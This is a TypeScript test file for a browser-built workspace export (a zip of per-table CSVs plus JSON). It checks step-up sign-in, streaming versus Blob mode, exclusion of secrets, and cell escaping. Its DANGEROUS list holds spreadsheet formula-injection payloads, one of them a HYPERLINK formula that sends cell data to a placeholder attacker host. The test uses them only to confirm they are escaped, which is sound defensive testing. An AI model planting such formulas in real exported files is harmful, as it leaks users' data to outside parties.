// BP-23 tests-first (tests-ahead draft): the full workspace export (F-S9-05, D562). It is built
// in the browser as a store-only .zip (our own small writer, CRC-32, no new dependency) of one
// CSV per table, written by the shared CSV writer (src/lib/ui/csv.ts, D171), plus one JSON file
// with raw values; streamed table by table to the chosen file on Chromium (File System Access),
// built from per-table chunks into a Blob on Firefox and WebKit, with a "Use Chrome" notice above
// about 1 GB. It needs a Google sign-in click within 5 minutes (SEC-45) and holds no secret.
//
// Module API these tests fix for the builder:
//   @/lib/auth/step-up   STEP_UP_MS = 300_000; recentSignIn({ signedInAtMs, nowMs }) -> boolean
//   @/lib/rights/export
//     exportWorkspace(db, { ws, signIn: { signedInAtMs, nowMs }, mode: "stream", sink: { write(bytes), close() } })
//     exportWorkspace(db, { ws, signIn, mode: "blob" }) -> { ok: true, files: string[], blob: Blob }
//       -> { ok: true, files } | { ok: false, code: "needs_sign_in" }  (nothing written when refused)
//     chooseExportMode({ hasFileSystemAccess, estimatedBytes }) -> "stream" | "blob" | "use_chrome"
//     LARGE_EXPORT_BYTES (about 1 GB)
import { describe, it, expect, afterEach } from "vitest";
import { readFileSync, readdirSync } from "node:fs";
import path from "node:path";
import { openMemoryDb, type Db } from "../support/db";
import { ROOT } from "../support/helpers";
import { FRESH, STALE, memorySink, readZip, count } from "../support/data-rights";
import { seedSequence } from "../support/approval";
import { STEP_UP_MS, recentSignIn } from "@/lib/auth/step-up";
import { exportWorkspace, chooseExportMode, LARGE_EXPORT_BYTES } from "@/lib/rights/export";

let db: Db | null = null;
afterEach(async () => {
  await db?.close();
  db = null;
});

const DANGEROUS = ['=HYPERLINK("https://evil.example/?d="&A2,"x")', "+1+1", "-2+3", "@SUM(A1)", "\t=1+1", "\r=1+1", "＝1+1", "＋1", "－1", "＠x"];

async function streamExport(d: Db, ws: string) {
  const sink = memorySink();
  const r = await exportWorkspace(d, { ws, signIn: FRESH, mode: "stream", sink });
  return { r, sink, zip: r.ok ? readZip(sink.bytes()) : new Map<string, string>() };
}

describe("BP-23 workspace export (F-S9-05, D562)", () => {
  it("the stream and the blob builds give a valid .zip with the same files: one CSV per table and one JSON", async () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "Export on Chromium, Firefox and WebKit downloads a valid .zip with the same files"
    db = await openMemoryDb();
    const s = await seedSequence(db);
    const { r, zip } = await streamExport(db, s.ws);
    expect(r.ok).toBe(true);
    const names = [...zip.keys()].sort();
    expect(names.filter((n) => n.endsWith(".json"))).toHaveLength(1);
    for (const t of ["accounts", "people", "sequences", "sequence_steps", "message_bodies"]) expect(names, t).toContain(`${t}.csv`);
    const blob = await exportWorkspace(db, { ws: s.ws, signIn: FRESH, mode: "blob" });
    expect(blob.ok).toBe(true);
    if (!blob.ok) return;
    const zip2 = readZip(new Uint8Array(await blob.blob.arrayBuffer()));
    expect([...zip2.keys()].sort()).toEqual(names);
    // The first export raises its own in-app notice (SEC-35, D568), so the second export holds one
    // more notification row; every other file is byte-for-byte the same.
    const NOTICE = "notifications_outbox.csv";
    for (const n of names.filter((x) => x !== NOTICE && x !== "workspace.json")) expect(zip2.get(n), n).toBe(zip.get(n));
    const tablesOf = (z: Map<string, string>) => {
      const t = (JSON.parse(z.get("workspace.json")!) as { tables: Record<string, unknown[]> }).tables;
      return { ...t, notifications_outbox: (t.notifications_outbox ?? []).length };
    };
    const one = tablesOf(zip);
    expect(tablesOf(zip2)).toEqual({ ...one, notifications_outbox: (one.notifications_outbox as number) + 1 });
    if (names.includes(NOTICE)) expect(zip2.get(NOTICE)!.split("\n").length).toBe(zip.get(NOTICE)!.split("\n").length + 1);
  });

  it("every exported cell is safe in Google Sheets; the JSON keeps the raw value", async () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "every cell safe (DB-100, DB-95, UI-67, SEC-31)"
    db = await openMemoryDb();
    const s = await seedSequence(db);
    for (const [i, v] of DANGEROUS.entries()) {
      await db.query("insert into accounts (workspace_id, domain_norm, status, name) values ($1, $2, 'universe', $3)", [s.ws, `danger-${i}.example.com`, v]);
    }
    const { zip } = await streamExport(db, s.ws);
    const csv = zip.get("accounts.csv")!;
    for (const v of DANGEROUS) {
      const escaped = `"'${v.replace(/"/g, '""')}"`;
      expect(csv, JSON.stringify(v)).toContain(escaped);
    }
    const json = [...zip.entries()].find(([n]) => n.endsWith(".json"))![1];
    for (const v of DANGEROUS) expect(json).toContain(JSON.stringify(v).slice(1, -1));
  });

  it("the export holds only this workspace and no secret: no AI key, Google token, pepper or device secret", async () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "no AI key, Google token, pepper or device secret"
    db = await openMemoryDb();
    const s = await seedSequence(db);
    const other = (await db.query<{ id: string }>("insert into workspaces (name) values ('Other') returning id")).rows[0].id;
    await db.query("insert into accounts (workspace_id, domain_norm, status, name) values ($1, 'canary-ws2.example.com', 'universe', 'Canary')", [other]);
    const fakeKey = ["sk", "ant", "api03", "x".repeat(24)].join("-");
    await db.query("insert into settings_local (name, value) values ('planted_secret', $1::jsonb)", [JSON.stringify({ key: fakeKey, token: "ya29.PLANTED-TOKEN" })]);
    const { zip } = await streamExport(db, s.ws);
    const all = [...zip.values()].join("\n");
    expect(all).not.toContain("canary-ws2.example.com");
    expect(all).not.toContain(fakeKey);
    expect(all).not.toContain("ya29.PLANTED-TOKEN");
    expect(all).not.toMatch(/pepper/i);
    expect([...zip.keys()].some((n) => n.search(/settings_local|idempotency|audit_heads/) >= 0)).toBe(false);
  });

  it("a large export is streamed in pieces to the file, never held whole in memory (UI-18)", async () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "Chromium streams to the chosen file"
    db = await openMemoryDb();
    const s = await seedSequence(db);
    await db.query(
      "insert into accounts (workspace_id, domain_norm, status, name) select $1, 'bulk-' || g || '.example.com', 'universe', repeat('Company ', 20) || g from generate_series(1, 3000) g",
      [s.ws],
    );
    const { sink, zip } = await streamExport(db, s.ws);
    expect(zip.get("accounts.csv")!.split("\n").length).toBeGreaterThan(3000);
    const total = sink.chunks.reduce((a, c) => a + c.length, 0);
    expect(sink.chunks.length).toBeGreaterThan(5);
    expect(Math.max(...sink.chunks.map((c) => c.length))).toBeLessThan(total / 2);
  });

  it("the mode follows the browser: stream with File System Access, else a Blob, and 'Use Chrome' above about 1 GB", () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "say \"Use Chrome for very large exports\" above about 1 GB"
    expect(LARGE_EXPORT_BYTES).toBeGreaterThanOrEqual(900_000_000);
    expect(LARGE_EXPORT_BYTES).toBeLessThanOrEqual(1_100_000_000);
    expect(chooseExportMode({ hasFileSystemAccess: true, estimatedBytes: 2e9 })).toBe("stream");
    expect(chooseExportMode({ hasFileSystemAccess: false, estimatedBytes: 5e6 })).toBe("blob");
    expect(chooseExportMode({ hasFileSystemAccess: false, estimatedBytes: 2e9 })).toBe("use_chrome");
  });

  it("without a Google sign-in click in the last 5 minutes nothing is exported", async () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "Export, deletion or DSR completion without a sign-in click in the last 5 minutes asks for the click and does nothing (SEC-45)"
    expect(STEP_UP_MS).toBe(300_000);
    expect(recentSignIn(FRESH)).toBe(true);
    expect(recentSignIn(STALE)).toBe(false);
    expect(recentSignIn({ signedInAtMs: null, nowMs: FRESH.nowMs })).toBe(false);
    db = await openMemoryDb();
    const s = await seedSequence(db);
    const sink = memorySink();
    const r = await exportWorkspace(db, { ws: s.ws, signIn: STALE, mode: "stream", sink });
    expect(r).toMatchObject({ ok: false, code: "needs_sign_in" });
    expect(sink.chunks).toEqual([]);
    expect(await count(db, "select 1 from audit_log where action like 'export%'")).toBe(0);
    const ok = await exportWorkspace(db, { ws: s.ws, signIn: FRESH, mode: "stream", sink });
    expect(ok.ok).toBe(true);
    expect(await count(db, "select 1 from audit_log where action like 'export%'")).toBe(1);
  });

  it("the zip is written by our own store-only writer: no zip package is added", () => {
    // @spec: prompts/BP-23-notifications-data-rights.md "a store-only .zip we write ourselves (CRC-32, no new dependency)"
    const pkg = JSON.parse(readFileSync(path.join(ROOT, "package.json"), "utf8")) as Record<string, Record<string, string>>;
    const deps = Object.keys({ ...pkg.dependencies, ...pkg.devDependencies });
    expect(deps.filter((d) => d.search(/zip|archiver|yazl|pako|fflate/i) >= 0)).toEqual([]);
    const src = readdirSync(path.join(ROOT, "src", "lib", "rights"));
    expect(src.some((f) => f.search(/zip/i) >= 0)).toBe(true);
  });
});
